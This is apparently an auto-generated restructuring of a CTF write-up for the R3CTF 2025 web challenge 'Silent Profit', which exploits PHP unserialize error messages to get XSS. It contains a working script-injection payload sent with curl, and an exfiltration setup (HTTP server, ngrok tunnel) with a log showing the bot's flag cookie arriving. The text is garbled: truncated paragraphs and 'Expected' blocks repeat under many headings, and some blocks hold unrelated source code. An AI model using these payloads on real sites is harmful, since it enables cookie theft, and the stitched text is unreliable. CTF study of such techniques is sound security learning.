# Silent Profit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F4A6AEADE8A87FEF`
> Repository: siunam321/CTF-Writeups
> Original path: R3CTF-2025/Web/Silent-Profit/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/R3CTF-2025/Web/Silent-Profit/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** R 3 CTF 2025
**Difficulty:** 

## Description

Contributor: @siunam, @m0z, @Masamune, @four0four, @stefanelul Solved by: @irogir 56 solves / 200 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Contributor: @siunam, @m0z, @Masamune, @four0four, @stefanelul Solved by: @irogir 56 solves / 200 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Silent Profit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Review
- Source Code Review (command 2)
- Source Code Review (command 3)
- Insecure Deserialization Without Gadget?

## Tools

curl, python, file, docker

## Phases

### exploitation: Source Code Review

Based on the PHP code, it seems like we'll need to provide GET parameter data, which will then get unserialize'd: In this challenge, we can download a file: After reading those files a little bit, it has 2 services, which are challenge and xxsbot, they are defined in web-silent-profit/docker-compose.yml: In service challenge, the source code is just those 2 lines of PHP code in the above. So, let's take a look at service xssbot! In this service, it'll run command node /app/bot.js after the Docke

```php
<?php 
show_source(__FILE__);
unserialize($_GET['data']);
```

**Expected:** const express = require('express');
[...]
const app = express();
[...]
const PORT = process.env?.BOT_PORT || 31337;
[...]
app.use(express.urlencoded({ extended: false }));
[...]
app.post('/report', async (req, res) => {
  [...]
});
[...]
app.listen(PORT, () => {
  console.log(`XSS bot running at port ${PORT}`);
});
...
app.post('/report', async (req, res) => {
  const { url } = req.body;

  if (!url || !url.startsWith('http://challenge/')) {
    return res.status(400).send('Invalid URL');
  }
  [...]
});
...
const puppeteer = require('puppeteer');
[...]
app.post('/report', async (req, res) => {
  [...]
  try {
    console.log(`[+] Visiting: ${url}`);
    const browser = await puppeteer.launch({
      headless: 'new',
      args: [
        '--no-sandbox',
        '--disable-setuid-sandbox',
      ]
    });
    [...]
  } catch (err) {
    [...]
  }
});
...
const flag = process.env['FLAG'] ?? '<REDACTED_FLAG>';
[...]
app.post('/report', async (req, res) => {
  [...]
  try {
    [...]
    await browser.setCookie({ name: 'flag', value: flag, domain: 'challenge' });
    const page = await browser.newPage();
    await page.goto(url, { waitUntil: 'networkidle2', timeout: 5000 });
    await

### exploitation: Source Code Review (command 2)

Based on the PHP code, it seems like we'll need to provide GET parameter data, which will then get unserialize'd: In this challenge, we can download a file: After reading those files a little bit, it has 2 services, which are challenge and xxsbot, they are defined in web-silent-profit/docker-compose.yml: In service challenge, the source code is just those 2 lines of PHP code in the above. So, let's take a look at service xssbot! In this service, it'll run command node /app/bot.js after the Docke

```bash
┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.06|19:12:21(HKT)]
└> file web-silent-profit.zip
web-silent-profit.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.06|19:12:23(HKT)]
└> unzip web-silent-profit.zip
Archive:  web-silent-profit.zip
   creating: web-silent-profit/
   creating: web-silent-profit/bot/
  inflating: web-silent-profit/bot/bot.js
  inflating: web-silent-profit/bot/Dockerfile
  inflating: web-silent-profit/bot/package-lock.json
  inflating: web-silent-profit/bot/package.json
  inflating: web-silent-profit/docker-compose.yml
   creating: web-silent-profit/html/
  inflating: web-silent-profit/html/index.php
```

**Expected:** const express = require('express');
[...]
const app = express();
[...]
const PORT = process.env?.BOT_PORT || 31337;
[...]
app.use(express.urlencoded({ extended: false }));
[...]
app.post('/report', async (req, res) => {
  [...]
});
[...]
app.listen(PORT, () => {
  console.log(`XSS bot running at port ${PORT}`);
});
...
app.post('/report', async (req, res) => {
  const { url } = req.body;

  if (!url || !url.startsWith('http://challenge/')) {
    return res.status(400).send('Invalid URL');
  }
  [...]
});
...
const puppeteer = require('puppeteer');
[...]
app.post('/report', async (req, res) => {
  [...]
  try {
    console.log(`[+] Visiting: ${url}`);
    const browser = await puppeteer.launch({
      headless: 'new',
      args: [
        '--no-sandbox',
        '--disable-setuid-sandbox',
      ]
    });
    [...]
  } catch (err) {
    [...]
  }
});
...
const flag = process.env['FLAG'] ?? '<REDACTED_FLAG>';
[...]
app.post('/report', async (req, res) => {
  [...]
  try {
    [...]
    await browser.setCookie({ name: 'flag', value: flag, domain: 'challenge' });
    const page = await browser.newPage();
    await page.goto(url, { waitUntil: 'networkidle2', timeout: 5000 });
    await

### exploitation: Source Code Review (command 3)

Based on the PHP code, it seems like we'll need to provide GET parameter data, which will then get unserialize'd: In this challenge, we can download a file: After reading those files a little bit, it has 2 services, which are challenge and xxsbot, they are defined in web-silent-profit/docker-compose.yml: In service challenge, the source code is just those 2 lines of PHP code in the above. So, let's take a look at service xssbot! In this service, it'll run command node /app/bot.js after the Docke

Documented artifact:
services:
  challenge:
    image: php:8-apache
    ports:
      - 8080:80
    volumes:
      - ./html/:/var/www/html
    restart: unless-stopped

  xssbot:
    build:
      context: ./bot
      dockerfile: Dockerfile
    ports:
      - 31337:31337
    working_dir: /app
    command: node /app/bot.js
    environment:
      - FLAG=<REDACTED_FLAG>
    restart: unless-stopped

**Expected:** const express = require('express');
[...]
const app = express();
[...]
const PORT = process.env?.BOT_PORT || 31337;
[...]
app.use(express.urlencoded({ extended: false }));
[...]
app.post('/report', async (req, res) => {
  [...]
});
[...]
app.listen(PORT, () => {
  console.log(`XSS bot running at port ${PORT}`);
});
...
app.post('/report', async (req, res) => {
  const { url } = req.body;

  if (!url || !url.startsWith('http://challenge/')) {
    return res.status(400).send('Invalid URL');
  }
  [...]
});
...
const puppeteer = require('puppeteer');
[...]
app.post('/report', async (req, res) => {
  [...]
  try {
    console.log(`[+] Visiting: ${url}`);
    const browser = await puppeteer.launch({
      headless: 'new',
      args: [
        '--no-sandbox',
        '--disable-setuid-sandbox',
      ]
    });
    [...]
  } catch (err) {
    [...]
  }
});
...
const flag = process.env['FLAG'] ?? '<REDACTED_FLAG>';
[...]
app.post('/report', async (req, res) => {
  [...]
  try {
    [...]
    await browser.setCookie({ name: 'flag', value: flag, domain: 'challenge' });
    const page = await browser.newPage();
    await page.goto(url, { waitUntil: 'networkidle2', timeout: 5000 });
    await

### analysis: Insecure Deserialization Without Gadget?

At the very beginning, we know that web-silent-profit/html/index.php only contains these 2 lines of PHP code: According to PHP's documentation about function unserialize, we can see this big warning: Since we can control the deserialized (Unserialized) data, the above code is vulnerable to insecure deserialization, or in PHP world, it's called PHP object injection. For more details about this vulnerability class, you can take a look at this amazing learning material from PortSwigger Web Security

```php
<?php 
show_source(__FILE__);
unserialize($_GET['data']);
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.06|20:06:00(HKT)]
└> php -a
[...]
php > echo serialize(new Error('alert(document.domain)'));
O:5:"Error":7:{s:10:"*message";s:39:"alert(document.domain)";s:13:"Errorstring";s:0:"";s:7:"*code";i:0;s:7:"*file";s:14:"php shell code";s:7:"*line";i:1;s:12:"Errortrace";a:0:{}s:15:"Errorprevious";N;}

### analysis: Insecure Deserialization Without Gadget? (command 2)

At the very beginning, we know that web-silent-profit/html/index.php only contains these 2 lines of PHP code: According to PHP's documentation about function unserialize, we can see this big warning: Since we can control the deserialized (Unserialized) data, the above code is vulnerable to insecure deserialization, or in PHP world, it's called PHP object injection. For more details about this vulnerability class, you can take a look at this amazing learning material from PortSwigger Web Security

**Expected:** ┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.06|20:06:00(HKT)]
└> php -a
[...]
php > echo serialize(new Error('alert(document.domain)'));
O:5:"Error":7:{s:10:"*message";s:39:"alert(document.domain)";s:13:"Errorstring";s:0:"";s:7:"*code";i:0;s:7:"*file";s:14:"php shell code";s:7:"*line";i:1;s:12:"Errortrace";a:0:{}s:15:"Errorprevious";N;}

### analysis: PHP Universal XSS Gadget (If Error Reporting Is On)

If we recall from the beginning, we can see that there are some error messages if we didn't provide any parameter: According to PHP documentation, the error_reporting configuration option's default value E_ALL, which shows every single error, warning, and notice. In Docker image php:8-apache, that option didn't get changed. Therefore, it'll show all error messages. Now, let's ask ourselves with this question: *Is it possible to achieve XSS via error messages from function unserialize?* If we Goo

```php
unserialize('foo'); // Notice: unserialize(): Error at offset 0 of 3 bytes in php-src/test.php on line 3
unserialize('i:12345678901234567890;'); // Warning: unserialize(): Numerical result out of range in php-src/test.php on line 4
unserialize('E:3:"foo";'); // Warning: unserialize(): Invalid enum name 'foo' (missing colon) in php-src/test.php on line 5
                           // Notice: unserialize(): Error at offset 0 of 10 bytes in php-src/test.php on line 5
unserialize('E:3:"fo:";'); // Warning: unserialize(): Class 'fo' not found in php-src/test.php on line 7
                           // Notice: unserialize(): Error at offset 0 of 10 bytes in php-src/test.php on line 7
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.06|20:39:50(HKT)]
└> curl http://s1.r3.ret.sh.cn:30109/\?data\=E:39:%22%3Cscript%3Ealert\(document.domain\)%3C/script%3E%22\;                           [...]
Warning:  unserialize(): Invalid enum name '&lt;script&gt;alert(document.domain)&lt;/script&gt;' (missing colon) in /var/www/html/index.php on line 3
[...]
...
[...]
"E:" uiv ":" ["] {
	[...]
	char *colon_ptr = memchr(str, ':', len);
	if (colon_ptr == NULL) {
		php_error_docref(NULL, E_WARNING, "Invalid enum name '%.*s' (missing colon)", (int) len, str);
		return 0;
	}
...
PHPAPI ZEND_COLD void php_verror(const char *docref, const char *params, int type, const char *format, va_list args)
{
	[...]
	/* get error text into buffer and escape for html if necessary */
	zend_string *buffer = vstrpprintf(0, format, args);

	if (PG(html_errors)) {
		zend_string *replace_buffer = escape_html(ZSTR_VAL(buffer), ZSTR_LEN(buffer));
		zend_string_free(buffer);

		if (replace_buffer) {
			buffer = replace_buffer;
		} else {
			buffer = zend_empty_string;
		}
	}
	[...]
}

### analysis: PHP Universal XSS Gadget (If Error Reporting Is On) (command 2)

If we recall from the beginning, we can see that there are some error messages if we didn't provide any parameter: According to PHP documentation, the error_reporting configuration option's default value E_ALL, which shows every single error, warning, and notice. In Docker image php:8-apache, that option didn't get changed. Therefore, it'll show all error messages. Now, let's ask ourselves with this question: *Is it possible to achieve XSS via error messages from function unserialize?* If we Goo

```php
unserialize('E:3:"foo";'); // Warning: unserialize(): Invalid enum name 'foo' (missing colon) in php-src/test.php on line 5
                           // Notice: unserialize(): Error at offset 0 of 10 bytes in php-src/test.php on line 5
unserialize('E:3:"fo:";'); // Warning: unserialize(): Class 'fo' not found in php-src/test.php on line 7
                           // Notice: unserialize(): Error at offset 0 of 10 bytes in php-src/test.php on line 7
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.06|20:39:50(HKT)]
└> curl http://s1.r3.ret.sh.cn:30109/\?data\=E:39:%22%3Cscript%3Ealert\(document.domain\)%3C/script%3E%22\;                           [...]
Warning:  unserialize(): Invalid enum name '&lt;script&gt;alert(document.domain)&lt;/script&gt;' (missing colon) in /var/www/html/index.php on line 3
[...]
...
[...]
"E:" uiv ":" ["] {
	[...]
	char *colon_ptr = memchr(str, ':', len);
	if (colon_ptr == NULL) {
		php_error_docref(NULL, E_WARNING, "Invalid enum name '%.*s' (missing colon)", (int) len, str);
		return 0;
	}
...
PHPAPI ZEND_COLD void php_verror(const char *docref, const char *params, int type, const char *format, va_list args)
{
	[...]
	/* get error text into buffer and escape for html if necessary */
	zend_string *buffer = vstrpprintf(0, format, args);

	if (PG(html_errors)) {
		zend_string *replace_buffer = escape_html(ZSTR_VAL(buffer), ZSTR_LEN(buffer));
		zend_string_free(buffer);

		if (replace_buffer) {
			buffer = replace_buffer;
		} else {
			buffer = zend_empty_string;
		}
	}
	[...]
}

### analysis: PHP Universal XSS Gadget (If Error Reporting Is On) (command 3)

If we recall from the beginning, we can see that there are some error messages if we didn't provide any parameter: According to PHP documentation, the error_reporting configuration option's default value E_ALL, which shows every single error, warning, and notice. In Docker image php:8-apache, that option didn't get changed. Therefore, it'll show all error messages. Now, let's ask ourselves with this question: *Is it possible to achieve XSS via error messages from function unserialize?* If we Goo

```python
xssPayload = 'alert(document.domain)'
serializedObjectString = f'E:{len(xssPayload)}:"{xssPayload}";'
print(serializedObjectString)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.06|20:39:50(HKT)]
└> curl http://s1.r3.ret.sh.cn:30109/\?data\=E:39:%22%3Cscript%3Ealert\(document.domain\)%3C/script%3E%22\;                           [...]
Warning:  unserialize(): Invalid enum name '&lt;script&gt;alert(document.domain)&lt;/script&gt;' (missing colon) in /var/www/html/index.php on line 3
[...]
...
[...]
"E:" uiv ":" ["] {
	[...]
	char *colon_ptr = memchr(str, ':', len);
	if (colon_ptr == NULL) {
		php_error_docref(NULL, E_WARNING, "Invalid enum name '%.*s' (missing colon)", (int) len, str);
		return 0;
	}
...
PHPAPI ZEND_COLD void php_verror(const char *docref, const char *params, int type, const char *format, va_list args)
{
	[...]
	/* get error text into buffer and escape for html if necessary */
	zend_string *buffer = vstrpprintf(0, format, args);

	if (PG(html_errors)) {
		zend_string *replace_buffer = escape_html(ZSTR_VAL(buffer), ZSTR_LEN(buffer));
		zend_string_free(buffer);

		if (replace_buffer) {
			buffer = replace_buffer;
		} else {
			buffer = zend_empty_string;
		}
	}
	[...]
}

### analysis: Do Not Use `zend_error`?

According to PHP's common comments from reviewing PECL proposals, we can see this section: zend_error() should only be used inside the engine. Inside PHP extensions only PHP's error functions [should] be used. Typically php_error_docref() is the best choice. php_error_docref() will extend the error message by extra information, like the current function name and properly escape output where needed. - https://wiki.php.net/internals/review_comments#don_t_use_zend_error With that said, function zen

```c
ZEND_API ZEND_COLD void zend_error(int type, const char *format, ...) {
	zend_error_impl(type, format);
}
```

**Expected:** static zend_always_inline int process_nested_object_data(UNSERIALIZE_PARAMETER, HashTable *ht, zend_long elements, zend_object *obj)
{
    [...]
    while (elements-- > 0) {
		[...]
		if ([...]) {
string_key:
			[...]
			if ([...]) {
				[...]
			} else {
				int ret = is_property_visibility_changed(obj->ce, &key);

				if (EXPECTED(!ret)) {
					if ([...]) {
						[...]
					} else if (!(obj->ce->ce_flags & ZEND_ACC_ALLOW_DYNAMIC_PROPERTIES)) {
						zend_error(E_DEPRECATED, "Creation of dynamic property %s::$%s is deprecated",
							ZSTR_VAL(obj->ce->name), zend_get_unmangled_property_name(Z_STR_P(&key)));
                        [...]
					}
                    [...]
				} else if ([...]) {
					[...]
				} else {
                    [...]
                }
                [...]
            }
        [...]
	}
    [...]
}
...
[...]
php > class Foo {}
php > $foo = new Foo();
php > $foo->hello = 'world';

Deprecated: Creation of dynamic property Foo::$hello is deprecated in php shell code on line 1
...
[...]
php > class Foo {
    function __construct() {
        $this->hello = 'world';
    }
}
new Foo();

Deprecated: Creation of dynamic property Foo::$hello is deprecated in php sh

### analysis: Do Not Use `zend_error`? (command 2)

According to PHP's common comments from reviewing PECL proposals, we can see this section: zend_error() should only be used inside the engine. Inside PHP extensions only PHP's error functions [should] be used. Typically php_error_docref() is the best choice. php_error_docref() will extend the error message by extra information, like the current function name and properly escape output where needed. - https://wiki.php.net/internals/review_comments#don_t_use_zend_error With that said, function zen

```c
#define zend_error_impl(type, format) do { \
		zend_string *filename; \
		uint32_t lineno; \
		va_list args; \
		get_filename_lineno(type, &filename, &lineno); \
		va_start(args, format); \
		zend_error_va_list(type, filename, lineno, format, args); \
		va_end(args); \
	} while (0)
```

**Expected:** static zend_always_inline int process_nested_object_data(UNSERIALIZE_PARAMETER, HashTable *ht, zend_long elements, zend_object *obj)
{
    [...]
    while (elements-- > 0) {
		[...]
		if ([...]) {
string_key:
			[...]
			if ([...]) {
				[...]
			} else {
				int ret = is_property_visibility_changed(obj->ce, &key);

				if (EXPECTED(!ret)) {
					if ([...]) {
						[...]
					} else if (!(obj->ce->ce_flags & ZEND_ACC_ALLOW_DYNAMIC_PROPERTIES)) {
						zend_error(E_DEPRECATED, "Creation of dynamic property %s::$%s is deprecated",
							ZSTR_VAL(obj->ce->name), zend_get_unmangled_property_name(Z_STR_P(&key)));
                        [...]
					}
                    [...]
				} else if ([...]) {
					[...]
				} else {
                    [...]
                }
                [...]
            }
        [...]
	}
    [...]
}
...
[...]
php > class Foo {}
php > $foo = new Foo();
php > $foo->hello = 'world';

Deprecated: Creation of dynamic property Foo::$hello is deprecated in php shell code on line 1
...
[...]
php > class Foo {
    function __construct() {
        $this->hello = 'world';
    }
}
new Foo();

Deprecated: Creation of dynamic property Foo::$hello is deprecated in php sh

### analysis: Do Not Use `zend_error`? (command 3)

According to PHP's common comments from reviewing PECL proposals, we can see this section: zend_error() should only be used inside the engine. Inside PHP extensions only PHP's error functions [should] be used. Typically php_error_docref() is the best choice. php_error_docref() will extend the error message by extra information, like the current function name and properly escape output where needed. - https://wiki.php.net/internals/review_comments#don_t_use_zend_error With that said, function zen

```c
static ZEND_COLD void zend_error_va_list(
		int orig_type, zend_string *error_filename, uint32_t error_lineno,
		const char *format, va_list args)
{
	zend_string *message = zend_vstrpprintf(0, format, args);
	zend_error_zstr_at(orig_type, error_filename, error_lineno, message);
	zend_string_release(message);
}
```

**Expected:** static zend_always_inline int process_nested_object_data(UNSERIALIZE_PARAMETER, HashTable *ht, zend_long elements, zend_object *obj)
{
    [...]
    while (elements-- > 0) {
		[...]
		if ([...]) {
string_key:
			[...]
			if ([...]) {
				[...]
			} else {
				int ret = is_property_visibility_changed(obj->ce, &key);

				if (EXPECTED(!ret)) {
					if ([...]) {
						[...]
					} else if (!(obj->ce->ce_flags & ZEND_ACC_ALLOW_DYNAMIC_PROPERTIES)) {
						zend_error(E_DEPRECATED, "Creation of dynamic property %s::$%s is deprecated",
							ZSTR_VAL(obj->ce->name), zend_get_unmangled_property_name(Z_STR_P(&key)));
                        [...]
					}
                    [...]
				} else if ([...]) {
					[...]
				} else {
                    [...]
                }
                [...]
            }
        [...]
	}
    [...]
}
...
[...]
php > class Foo {}
php > $foo = new Foo();
php > $foo->hello = 'world';

Deprecated: Creation of dynamic property Foo::$hello is deprecated in php shell code on line 1
...
[...]
php > class Foo {
    function __construct() {
        $this->hello = 'world';
    }
}
new Foo();

Deprecated: Creation of dynamic property Foo::$hello is deprecated in php sh

### exploitation: Exploitation

Armed with above information, we can get the flag by: Setup our own HTTP server: Setup port forwarding with ngrok: Send the following serialized object string to the bot, which exfiltrate the flag cookie to our attacker server: Payload generator: Serialized object string: Nice!!

```bash
┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.07|14:11:55(HKT)]
└> python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/R3CTF-2025/Web/Silent-Profit)-[2025.07.07|14:12:46(HKT)]
└> ngrok tcp 8000           
[...]
Forwarding                    tcp://0.tcp.jp.ngrok.io:16499 -> localhost:8000                             
[...]
...
[...]
127.0.0.1 - - [07/Jul/2025 14:21:41] "GET /?flag=<REDACTED_FLAG> HTTP/1.1" 200 -

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `R3CTF-2025/Web/Silent-Profit/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/R3CTF-2025/Web/Silent-Profit/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
